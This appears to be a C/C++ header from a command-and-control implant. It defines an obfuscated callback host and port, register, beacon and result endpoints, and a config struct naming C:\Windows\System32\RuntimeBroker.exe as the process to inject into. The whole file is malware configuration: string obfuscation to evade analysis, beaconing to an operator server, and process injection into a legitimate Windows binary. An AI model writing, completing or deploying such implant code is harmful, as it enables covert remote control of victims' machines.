#pragma once
#include <windows.h>
#include <wininet.h>
#include "crt/Mystring.h"
#include "crt/MyWstring.h"
#include "Utils/obfuscate.h"

#define LHOST                AY_OBFUSCATE(L"192.168.0.104")
#define LPORT                8443
#define REGISTER_ENDPOINT    AY_OBFUSCATE(L"/register")
#define BEACON_ENDPOINT      AY_OBFUSCATE(L"/beacon")
#define RESULT_ENDPOINT      AY_OBFUSCATE(L"/result")
#define INJECT_PATH          AY_OBFUSCATE(L"C:\\Windows\\System32\\RuntimeBroker.exe")

struct AgentConfig {
    MyString       AgentID;
    const wchar_t* HOST;
    INTERNET_PORT  PORT;
    const wchar_t* RegisterEndpoint;
    const wchar_t* BeaconLoopEndpoint;
    const wchar_t* ResultEndpoint;
    const wchar_t* pathToInject;
};

AgentConfig GetAgentConfig();
